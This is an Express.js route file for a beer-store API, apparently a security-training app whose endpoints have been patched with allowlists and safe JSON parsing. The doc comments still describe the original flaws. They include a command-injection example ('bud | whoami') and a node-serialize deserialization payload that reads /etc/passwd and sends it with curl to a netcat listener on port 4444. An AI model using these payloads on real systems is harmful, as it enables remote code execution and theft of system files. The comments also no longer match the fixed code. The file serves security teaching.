'use strict';

// Add HTML escaping function
const escapeHtml = (unsafe) => {
    if (typeof unsafe !== 'string') return String(unsafe);
    return unsafe
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;")
        .replace(/'/g, "&#039;");
};

module.exports = (app, db) => {

    //Get System/ warehouse information
    /**
     * GET /v1/status/{brand}
     * @summary Check if brand website is available through curl (RCE - Remote Code Execution)
     * @description command execution - brand="bud | whoami"
     * @tags system
     * @param {string} brand.path.required - the beer brand you want to test
     */
    app.get('/v1/status/:brand', (req, res) => {
    const axios = require('axios');
    const brand = encodeURIComponent(req.params.brand);
    
    // Create a safe mapping of allowed brands
    const brandMap = {
        'budweiser': 'https://www.budweiser.com',
        'heineken': 'https://www.heineken.com', 
        'guinness': 'https://www.guinness.com',
        'corona': 'https://www.corona.com'
    };
    
    // Check if brand exists in our mapping
    const normalizedBrand = req.params.brand.toLowerCase();
    if (!brandMap[normalizedBrand]) {
        return res.status(400).json({ 
            error: 'Brand not supported',
            supportedBrands: Object.keys(brandMap)
        });
    }
    
    // Use the mapped URL instead of constructing from user input
    axios.get(brandMap[normalizedBrand], { 
        timeout: 5000,
        headers: {
            'User-Agent': 'Mozilla/5.0 (Security Test)'
        }
    })
    .then(response => {
        const safeOutput = escapeHtml(response.data);
        res.send(safeOutput);
    })
    .catch(error => {
        console.error('Error:', error);
        res.status(500).send('Error occurred while checking status');
    });
});

    //redirect user to brand
    /**
     * GET /v1/redirect/
     * @summary Redirect the user the beer brand website (Insecure redirect)
     * @Author 
     * @tags system
     * @param {string} url.query.required - the beer brand you want to redirect to
     */
app.get('/v1/redirect/', (req, res, next) => {
    const url = req.query.url;
    
    if (!url) {
        return res.status(400).json({ error: 'URL parameter is required' });
    }
    
    // Create a mapping of allowed redirects (completely safe)
    const allowedRedirects = {
        'budweiser': 'https://www.budweiser.com',
        'heineken': 'https://www.heineken.com',
        'guinness': 'https://www.guinness.com'
    };
    
    // Check if the requested URL is in our allowed list
    if (allowedRedirects[url]) {
        console.log('Safe redirect to:', allowedRedirects[url]);
        return res.redirect(allowedRedirects[url]);
    }
    
    // If not in the mapping, return error
    return res.status(400).json({ 
        error: 'Redirect not allowed',
        allowedRedirects: Object.keys(allowedRedirects)
    });
});

    //initialize list of beers
    /**
     * POST /v1/init/
     * @summary Initalize beers from object (Insecure Object Deserialization)
     * @description 
            {"rce":"_$$ND_FUNC$$_function ()
            {require('child_process').exec(
            '/bin/sh -c \"cat /etc/passwd | tr \'\n\' \' \' | curl -d @- localhost:4444\"',
            function(error, stdout, stderr)
            {console.log(stdout) }
            );} () "}


            netcat -l 4444
     * @Author Insecure Object Deserialization
     * @tags system
     * @param {object} request.body.required - the beer brand you want to test
     */
    app.post('/v1/init', (req, res) => {
    try {
        // 1. Check if body exists
        if (!req.body || typeof req.body !== 'object') {
            return res.status(400).json({ 
                error: 'Request body must be a JSON object' 
            });
        }

        // 2. Use safe JSON parsing instead of node-serialize
        // The 'object' field should contain JSON string
        const body = req.body.object;
        
        if (typeof body !== 'string') {
            return res.status(400).json({ 
                error: 'The "object" field must be a JSON string' 
            });
        }

        // 3. Parse JSON safely (NOT node-serialize)
        const parsedData = JSON.parse(body);
        
        // 4. Validate the structure
        if (!parsedData || typeof parsedData !== 'object') {
            return res.status(400).json({ 
                error: 'Invalid data format: expected an object' 
            });
        }

        // 5. Validate expected beer properties (if any)
        // This depends on what your app expects
        const allowedProperties = ['name', 'brewery', 'style', 'abv', 'ibu', 'color', 'description'];
        const validatedData = {};
        
        // Only include allowed properties
        for (const prop of allowedProperties) {
            if (parsedData[prop] !== undefined) {
                validatedData[prop] = parsedData[prop];
            }
        }

        // 6. Process the data (example - you might want to save to database)
        // For now, just log and return success
        console.log('Received valid beer data:', Object.keys(validatedData));
        
        // Example: Save to database (uncomment if needed)
        // await db.beer.create(validatedData);
        
        // 7. Return success response
        res.status(200).json({
            success: true,
            message: 'Beer data processed successfully',
            data: validatedData,
            note: 'Data was validated and sanitized before processing'
        });
        
    } catch (error) {
        console.error('Initialization error:', error);
        
        // Handle specific error types
        if (error instanceof SyntaxError) {
            return res.status(400).json({ 
                error: 'Invalid JSON format in the "object" field' 
            });
        }
        
        if (error instanceof TypeError) {
            return res.status(400).json({ 
                error: 'Invalid data type in the request' 
            });
        }
        
        // Generic error for unexpected issues
        res.status(500).json({ 
            error: 'Internal server error during initialization',
            details: process.env.NODE_ENV === 'development' ? error.message : undefined
        });
    }
    });

    //perform a test on an endpoint
    /**
     * GET /v1/test/
     * @summary Perform a get request on another url in the system (SSRF - Server Side Request Forgery)
     * @tags system
     * @param {string} url.query.required - the beer brand you want to redirect to
     */
app.get('/v1/test/', (req, res) => {
    const axios = require('axios');
    const urlKey = req.query.url;
    
    if (!urlKey) {
        return res.status(400).json({ error: "No url parameter provided" });
    }
    
    // Create a whitelist of allowed internal endpoints for testing
    const allowedTestUrls = {
        'status-api': 'http://localhost:5000/v1/status/budweiser',
        'order-api': 'http://localhost:5000/v1/order',
        'health-check': 'http://localhost:5000/health'
    };
    
    // Check if the requested URL is in our whitelist
    if (!allowedTestUrls[urlKey]) {
        return res.status(400).json({ 
            error: "URL not allowed for testing",
            allowedUrls: Object.keys(allowedTestUrls)
        });
    }
    
    // Use the predefined URL from our whitelist
    axios.get(allowedTestUrls[urlKey], {
        timeout: 3000, // Short timeout for internal calls
        headers: {
            'User-Agent': 'Internal-Test/1.0'
        }
    })
    .then(response => {
        res.json({ 
            response: response.status,
            data: response.data 
        });
    })
    .catch(error => {
        console.error('Test request error:', error.message);
        res.status(500).json({ 
            error: 'Test request failed',
            message: error.message 
        });
    });
});
};